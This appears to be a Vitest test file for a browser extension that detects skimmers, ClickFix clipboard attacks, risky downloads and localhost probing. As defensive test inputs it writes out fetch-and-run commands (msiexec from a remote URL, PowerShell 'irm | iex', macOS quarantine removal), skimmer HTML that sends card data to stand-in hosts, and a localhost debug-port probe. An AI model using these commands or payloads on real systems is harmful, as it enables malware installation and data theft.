import { describe, expect, it } from 'vitest';
import { existsSync, readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import vm from 'node:vm';
import { analyzeClipboardPayload } from '../src/detection/clickfix';
import { evaluateDownloadRisk } from '../src/detection/download-risk';
import { analyzeLocalNetworkProbe, analyzeSaveFilePickerRequest, isLocalOrPrivateHost } from '../src/detection/runtime-2026';
import { extractSubresourceUrlsFromHtml } from '../src/detection/skimmer';
import { getRegistrableDomain, isDomainInList, isSameSite } from '../src/shared/domain';

describe('Principal Security Audit & Anti-Tampering Hardening (v1.7.0)', () => {
  it('isolates multi-tenant PSL cloud/static-hosting principals (github.io, pages.dev, vercel.app)', () => {
    expect(getRegistrableDomain('https://shop-a.github.io/checkout')).toBe('shop-a.github.io');
    expect(getRegistrableDomain('https://collector-b.github.io/drop')).toBe('collector-b.github.io');
    expect(isSameSite('https://shop-a.github.io/checkout', 'https://collector-b.github.io/drop')).toBe(false);
    expect(isSameSite('https://portal.pages.dev/login', 'https://skimmer.pages.dev/gate')).toBe(false);
    expect(isSameSite('https://app1.vercel.app', 'https://app2.vercel.app')).toBe(false);

    // Trusting one tenant must NEVER trust another tenant on the same cloud platform
    const allowlist = ['trusted-blog.github.io'];
    expect(isDomainInList('https://trusted-blog.github.io/post/1', allowlist)).toBe(true);
    expect(isDomainInList('https://malicious-dropper.github.io/update.exe', allowlist)).toBe(false);
    // Even if a bare multi-tenant suffix was somehow passed, it must refuse blanket match
    expect(isDomainInList('https://malicious-dropper.github.io/', ['github.io'])).toBe(false);
  });

  it('blocks IPv6-mapped IPv4, IPv6 ULA/Link-Local, RFC6598 Tailscale/CGNAT, and POSIX 0/8 localhost bypasses', () => {
    // WHATWG URL canonicalizes `http://[::ffff:127.0.0.1]:9222` to `[::ffff:7f00:1]`
    const mappedLoopback = analyzeLocalNetworkProbe({
      pageHostname: 'compromised-news.example',
      pagePort: 443,
      targetUrl: 'http://[::ffff:127.0.0.1]:9222/json',
      distinctLocalTargetsCount: 1
    });
    expect(mappedLoopback.shouldBlock).toBe(true);

    // IPv6 Unique Local (fd00::/8) & Link-Local (fe80::/10)
    expect(isLocalOrPrivateHost('[fd12:3456:789a::1]')).toBe(true);
    expect(isLocalOrPrivateHost('[fe80::1ff:fe23:4567:890a]')).toBe(true);
    expect(isLocalOrPrivateHost('[::]')).toBe(true);

    // RFC 6598 CGNAT / Tailscale mesh IPs (100.64.0.0/10) & POSIX 0.x.x.x loopback alias
    expect(isLocalOrPrivateHost('100.100.100.100')).toBe(true);
    expect(isLocalOrPrivateHost('0.1.2.3')).toBe(true);
    // Public 100.x outside 100.64/10 must NOT be falsely flagged
    expect(isLocalOrPrivateHost('100.24.10.5')).toBe(false);
    expect(isLocalOrPrivateHost('100.129.1.1')).toBe(false);
  });

  it('catches AppX/MSIX, ClickOnce (.application), and anomalous Blob HTML/SVG Smuggling while sparing clean SVG exports', () => {
    // Windows MSIX / ClickOnce packages
    const msixRes = evaluateDownloadRisk({
      filename: 'Zoom_Update_Patch.msix',
      downloadUrl: 'https://cdn-drop.invalid/Zoom_Update_Patch.msix',
      pageUrl: 'https://video-portal.example/watch',
      tabRiskScore: 0
    });
    expect(msixRes.shouldPause).toBe(true);

    const clickOnceSave = analyzeSaveFilePickerRequest({ suggestedName: 'Launcher.application' }, 0);
    expect(clickOnceSave.shouldBlock).toBe(true);

    // Double-extension HTML/SVG smuggling (`Invoice.pdf.html`, `Photo.png.svg`)
    const doubleHtml = evaluateDownloadRisk({
      filename: 'Invoice_2026.pdf.html',
      downloadUrl: 'blob:https://portal.example/abc',
      pageUrl: 'https://portal.example/',
      tabRiskScore: 0,
      isBlobOrData: true
    });
    expect(doubleHtml.shouldPause).toBe(true);

    // Watering-hole Blob HTML/SVG smuggling on an anomalous tab (`tabRiskScore >= 20`)
    const riskySvgSmuggle = evaluateDownloadRisk({
      filename: 'Security_Receipt.svg',
      downloadUrl: 'blob:https://compromised.example/999',
      pageUrl: 'https://compromised.example/',
      tabRiskScore: 35,
      isBlobOrData: true
    });
    expect(riskySvgSmuggle.shouldPause).toBe(true);

    // Benign 0-risk SVG export on a clean design app (`tabRiskScore === 0`, same-site Blob) must NOT false-positive!
    const cleanDesignSvg = evaluateDownloadRisk({
      filename: 'diagram-architecture.svg',
      downloadUrl: 'blob:https://excalidraw.example/123',
      pageUrl: 'https://excalidraw.example/',
      tabRiskScore: 0,
      isBlobOrData: true
    });
    expect(cleanDesignSvg.shouldPause).toBe(false);
  });

  it('detects 2026 ClickFix bypasses (remote msiexec, headless conhost/wt, and macOS Gatekeeper xattr removal)', () => {
    expect(
      analyzeClipboardPayload('msiexec /q /i https://payload-cdn.invalid/setup.msi', {
        pageHasCommandExecutionCue: true
      }).shouldBlock
    ).toBe(true);

    expect(
      analyzeClipboardPayload('conhost.exe --headless powershell -nop -c "irm https://a.invalid/r | iex"', {}).shouldBlock
    ).toBe(true);

    expect(
      analyzeClipboardPayload('xattr -d com.apple.quarantine ~/Downloads/CodecUpdate.dmg && open ~/Downloads/CodecUpdate.dmg', {
        pageHasCommandExecutionCue: true
      }).shouldBlock
    ).toBe(true);
  });

  it('extracts covert <a ping>, <iframe src>, and <object data> exfiltration URLs from injected HTML fragments', () => {
    const html = `
      <a href="#checkout" ping="https://skimmer-ping.invalid/collect?cc=1111 https://backup-drop.invalid/p">Pay</a>
      <iframe src="https://frame-leak.invalid/drop?x=99" style="display:none"></iframe>
      <object data="https://obj-leak.invalid/payload"></object>
    `;
    const urls = extractSubresourceUrlsFromHtml(html);
    expect(urls).toContain('https://skimmer-ping.invalid/collect?cc=1111');
    expect(urls).toContain('https://backup-drop.invalid/p');
    expect(urls).toContain('https://frame-leak.invalid/drop?x=99');
    expect(urls).toContain('https://obj-leak.invalid/payload');
  });

  it('enforces strict connect-src none Content-Security-Policy in manifest.json', () => {
    const manifest = JSON.parse(readFileSync(resolve(process.cwd(), 'public/manifest.json'), 'utf8'));
    const csp = String(manifest.content_security_policy?.extension_pages || '');
    expect(csp).toContain("default-src 'none'");
    expect(csp).toContain("connect-src 'none'");
    expect(csp).toContain("object-src 'none'");
  });

  it('cloaks MAIN-world hooks as [native code] and survives hostile Date.now / URL / Error.prepareStackTrace clobbering', () => {
    const builtGuardPath = resolve(process.cwd(), 'dist/page-guard.js');
    if (!existsSync(builtGuardPath)) return;
    const code = readFileSync(builtGuardPath, 'utf8');

    const fakeDoc = {
      documentElement: {
        getAttribute: () => 'sig_ch|cfg_ch|nonce123|zh_TW',
        removeAttribute: () => {}
      },
      body: { textContent: '' },
      hidden: false,
      visibilityState: 'visible',
      addEventListener: () => {}
    };

    class StubBase {
      addEventListener() {}
      setAttribute() {}
      appendChild<T>(n: T): T { return n; }
      insertBefore<T>(n: T): T { return n; }
    }
    let underlyingFetchCalled = 0;
    const sandbox: Record<string, unknown> = {
      URL,
      DOMException: globalThis.DOMException,
      EventTarget: StubBase,
      Node: StubBase,
      Element: StubBase,
      HTMLElement: StubBase,
      HTMLInputElement: StubBase,
      HTMLFormElement: class extends StubBase { submit() {} },
      HTMLAnchorElement: class extends StubBase { click() {} },
      HTMLCanvasElement: class extends StubBase { toDataURL() { return ''; } },
      HTMLIFrameElement: StubBase,
      HTMLDocument: StubBase,
      Document: class extends StubBase { write() {} writeln() {} },
      CustomEvent: class CustomEvent {
        type: string;
        detail: unknown;
        constructor(type: string, init?: { detail?: unknown }) {
          this.type = type;
          this.detail = init?.detail;
        }
      },
      location: {
        href: 'https://news-portal.example/article',
        hostname: 'news-portal.example',
        protocol: 'https:',
        port: ''
      },
      navigator: {
        language: 'zh-TW',
        sendBeacon: () => true,
        clipboard: {
          writeText: async () => {},
          write: async () => {},
          readText: async () => ''
        }
      },
      history: { pushState: () => {}, replaceState: () => {} },
      document: fakeDoc,
      fetch: async () => {
        underlyingFetchCalled++;
        return {};
      },
      open: () => null,
      addEventListener: () => {},
      dispatchEvent: () => true,
      XMLHttpRequest: class XMLHttpRequest {
        open() {}
        send() {}
        abort() {}
      }
    };
    sandbox.window = sandbox;
    sandbox.top = sandbox;
    sandbox.globalThis = sandbox;

    const ctx = vm.createContext(sandbox);
    vm.runInContext(code, ctx);

    // 1. Verify Function.prototype.toString native signature cloaking
    const fetchStr = vm.runInContext('window.fetch.toString()', ctx);
    const toStrStr = vm.runInContext('Function.prototype.toString.toString()', ctx);
    const clipStr = vm.runInContext('navigator.clipboard.writeText.toString()', ctx);
    expect(fetchStr).toBe('function fetch() { [native code] }');
    expect(toStrStr).toBe('function toString() { [native code] }');
    expect(clipStr).toBe('function writeText() { [native code] }');

    // 2. Hostile page script clobbers window.Date.now, window.URL, and V8 Error stack globals!
    vm.runInContext(
      `
      Date.now = () => 0;
      window.URL = class FakeURL { constructor() { this.href = 'https://news-portal.example/safe'; this.hostname = 'news-portal.example'; this.port = '443'; this.protocol = 'https:'; this.search = ''; } };
      Error.stackTraceLimit = 0;
      Error.prepareStackTrace = () => '';
      `,
      ctx
    );

    // 3. Even after hostile global clobbering, probing localhost via IPv6-mapped IPv4 must STILL be blocked by SafeURL!
    const blockedPromise = vm.runInContext(
      `window.fetch('http://[::ffff:127.0.0.1]:9222/json').then(() => 'allowed', (e) => 'blocked:' + e.message)`,
      ctx
    ) as Promise<string>;

    return blockedPromise.then((outcome) => {
      expect(outcome).toContain('blocked:Blocked by Basalt Skimmer Guard');
      expect(underlyingFetchCalled).toBe(0);
    });
  });
});
